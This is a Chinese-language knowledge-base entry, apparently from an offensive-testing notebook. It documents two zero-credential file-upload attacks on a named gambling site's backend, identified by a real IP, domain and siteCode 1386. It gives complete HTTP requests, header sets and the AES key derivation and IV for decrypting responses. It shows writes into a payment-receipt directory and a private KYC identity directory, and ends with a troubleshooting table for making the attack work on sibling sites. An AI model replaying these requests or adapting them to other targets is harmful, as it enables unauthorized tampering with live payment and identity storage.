# siteCode 1386（主站 146.103.79.17 的 api_domain = a13g05s9.gbhhdjsym071508.cc）两条零凭据上传写面

> 与既有条目的关系：`uploadpay` 同端点已在 kb#608 记录五个实例（siteCode 526/1565/1382/3531/3723），本条补 **1386 第六实例**；
> `backstage/upload KYC_HIP` 已在 kb#555 记录（siteCode 3723，**需先 getFastLogin 得 guest 会话**），本条证明在 1386 上
> **连 guest 会话都不需要**（无 token 无会话直写实名凭证私有目录）。机理相同，前提更弱。

## 适用条件
- 目标为同族博彩站群主站**同后端的 `/hall/api` 网关**（响应带 `X-Env-Go-Biz-*`）；主站前端域直打 `/hall/api/*` 多为 SPA 404 / 310B 假阴性。
- **零账号零凭据**：请求头 `token` 整字段删除即受理（认证 fail-open）；② 连 `getFastLogin` 的 guest 会话都不需要。
- 一个 ≥84B 合法 PNG（自造测试图，切勿投递真实证件/他人材料）。
- chipher 响应解密：`k1 = md5(gtoken + md5(gtoken))[2:18]`，`gtoken` 为匿名 `GET/POST /hall/api/gohal/getSysInfo` 公开下发的静态游客 token（**仅派生密钥，不参与鉴权**）；AES-128-CBC / ZeroPadding / `IV=5421698523412578`，响应体 base64。

## 固定头集
```
siteCode: 1386
currency: CNY
language: zh-CN
platformType: 5
Web-Version: v7.6.7
devicetype: PC_Windows
domain: <主站域>
Origin: https://<主站域>
Referer: https://<主站域>/
x-device: 0-1
```
（`uploadpay` 分支另加 `x-data-mode: chipher`；`token` 头**不出现**）

## 档位基线（先跑，排除统一伪造 200）
| 请求 | 响应 | 判读 |
|---|---|---|
| `POST /hall/api/finance/certify/<随机action>` multipart | `404 / 9B` `Not Found`，md5=9d1ead73e678fa2f51a70a933b0bf017，**无 x-env-* 头** | 网关未挂载档 |
| `POST .../uploadpay` multipart 无文件字段 | `200 / 94B` `{"errorCode":41050,"code":0,"msg":"操作失败(error : <hex>)"}` | handler 已挂载、只消费 multipart，**不是身份门** |
| `POST /hall/api/backstage/upload` 缺 `Upload-Business-Id` | `200 / 90B` `{"errorCode":4112402,"code":402,"msg":"操作失败，请联系客服"}` | 受理由 biz-id 驱动 |
| 同上但 `Upload-Business-Id: qaRnd53611`（白名单外） | 同上 90B / 4112402 | 非通配伪造 |

## ① uploadpay → 生产 OSS 支付凭证目录 pay/
```
POST /hall/api/finance/certify/uploadpay HTTP/1.1
Host: a13g05s9.gbhhdjsym071508.cc
siteCode: 1386
currency: CNY
x-data-mode: chipher
Content-Type: multipart/form-data; boundary=----u

------u
Content-Disposition: form-data; name="uploadfile"; filename="probe.png"
Content-Type: image/png

<10433B 自造 PNG>
------u--
```
→ `200 / 512B`，响应头 `X-Env-Go-Biz-Finance-Center: 0`，解密：
```json
{"code":1,"msg":"返回成功","data":{
  "fileName":"ebc1bd6ccbe77175b4cc1794284548333374932.png",
  "fileSize":10433,
  "serverDir":"pay/ebc1bd6ccbe77175b4cc1794284548333374932.png",
  "successLinks":["https://glg2ra-1386-ppp.oss-accelerate.aliyuncs.com/pay/ebc1bd6ccbe77175b4cc1794284548333374932.png"]}}
```
第二发（换 5591B PNG）→ 仍 `code:1`，key 全新 `67b46cae5ad9f548008d1794284551431542178.png`、`fileSize=5591`。
⇒ 受理稳定；**key 每发随机**，他人对象 key 不可预测，不是可枚举读面。

## ② backstage/upload → 实名凭证私有目录 + V4 预签名读链（零会话）
前提削弱证据先做：`POST /hall/api/member/getFastLogin` → `200 / 74B` `{"errorCode":41032006,"code":2006,"msg":"参数异常"}` + `X-Env-Go-Biz-Member-Center-V2: 0`
⇒ **未取得 guest 会话**。在此状态下：
```
POST /hall/api/backstage/upload HTTP/1.1
Host: a13g05s9.gbhhdjsym071508.cc
siteCode: 1386
Upload-Business-Id: KYC_HIP
Image-Validation-Mode: loose
Content-Type: multipart/form-data; boundary=----k
（无 token 头、无任何 Cookie / 会话）

------k
Content-Disposition: form-data; name="x"

1
------k
Content-Disposition: form-data; name="uploadfile"; filename="probe.png"
Content-Type: image/png

<5591B 自造 PNG>
------k--
```
→ `200 / 261B`，`X-Env-Go-Biz-Backstage: 0`
```json
{"code":1,"msg":"返回成功","time":1794284721,"data":{
  "url":"{$WG_BUCKET_SITE$}/siteadmin/private/kyc/hip/b5c4a2c3cf4ef159adc45667b8b832be.png?Expires=1794288321&OSSAccessKeyId=<REDACTED>&Signature=<REDACTED>"}}
```
第二发（带 token 头）→ `200 / 265B`，key 换成 `7f87ce5de4a01c195e1dad7e60e4d6e0.png` 与另一组 Signature ⇒ 稳定、key 每发随机。
`data.url` 中的 `{$WG_BUCKET_SITE$}` 为未渲染占位符，复用时需替换成实际 bucket 域名（kb#555 在 3723 上取到的是完整签名 URL，可直接回读）。

## 判据汇总
1. 随机 action 404/9B 且无 x-env 头 → 排除网关统一伪造 200。
2. `uploadpay`：`200` + `X-Env-Go-Biz-Finance-Center: 0` + 解密 `code:1` + `serverDir` 以 `pay/` 开头 + `successLinks` 指向 `<bucket>-1386-ppp.oss-accelerate.aliyuncs.com`。
3. `backstage/upload`：`200` + `X-Env-Go-Biz-Backstage: 0` + `code:1` + `data.url` 含 `siteadmin/private/kyc/hip/` 与 `Expires`/`Signature`。
4. 两发两 key → 稳定复现而非偶发。
5. 白名单分叉：删 biz-id 或换白名单外值 → 4112402。

## 回读边界（本实例未直证）
- 主站同源 `GET /pay/<key>.png` → `404 / 139B`（`{"status":404,...,"path":"/pay/...png"}`，`X-Env-paycenter-main: 0`）
- `GET /siteadmin/private/kyc/hip/<key>.png` → `404 / 552B` openresty
  ⇒ **本站主站未配 `/pay` 与 `/siteadmin` 反代**（与 kb#608 的 1565 实例同形）。
- 未向 `*.oss-accelerate.aliyuncs.com` 或任何第三方 OSS/STS 域发出请求（红线）：URL / OSSAccessKeyId 仅作字符串登记。
  因此「对象真实存在、公有可读」在本实例未直接取证；写入结论依据 `code:1` + `serverDir` + `successLinks` + 两发两 key + 白名单分叉。
  kb#608 已在同族五实例直证回读 `200` / `md5(body)==ETag` / `x-oss-object-type: Normal`，属同族先验，不作本站观测。

## 影响与边界（如实）
- 坐实：未认证身份可对**生产支付凭证目录 `pay/`** 与**实名凭证私有目录 `siteadmin/private/kyc/hip/`** 写入，并取得私有对象的临时授权读链（1h）。
- 不构成：上分/出款成功；`code:1` 与 serverDir/successLinks 回吐 ≠ 订单关联或凭证审核采信。
- 未试路径穿越写（kb#608 已判死：`filename="../.."` 会被规范化回 `pay/<随机key>.png`），未做任何灌写。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 404 / 9B | action 名错，或该 siteCode 未挂载；先跑随机 action 对照 |
| 86~94B / `41050 操作失败` | **载体错**：必须真 `multipart/form-data` + boundary，字段名必须精确 `uploadfile`；JSON 体或 `file/uploadFile/payFile/img/image` 全是假阴性（kb#608 记录过 3723 因 `text/plain` 包 multipart + 66B PNG 造成的假阴性） |
| 74~106B / `41050 格式不符` | 内容不是合法图片，或扩展名不在白名单（服务端真实图片解析 + 重编码） |
| `410099 当前设备已被登出` | token 头填了随机假值；本 handler 不认 token，直接删掉该头 |
| 解密乱码 | `k1` 派生错（gtoken 必须取自同 siteCode 的 getSysInfo），或试固定 `staticK1`（526/3723 = `46233ef7d5e864a0`） |
| 主站 `/pay/<key>` 404 | 该 siteCode 主站未配反代（1386 如此），走 OSS bucket 直链；或先确认 bucket 名 `<bucket>-1386-ppp` |
| backstage 恒 4112402 | `Upload-Business-Id` 缺失/不在白名单；打同族站点时优先枚举 business-id（claim / publicityPlaza / KYC_HIP / …） |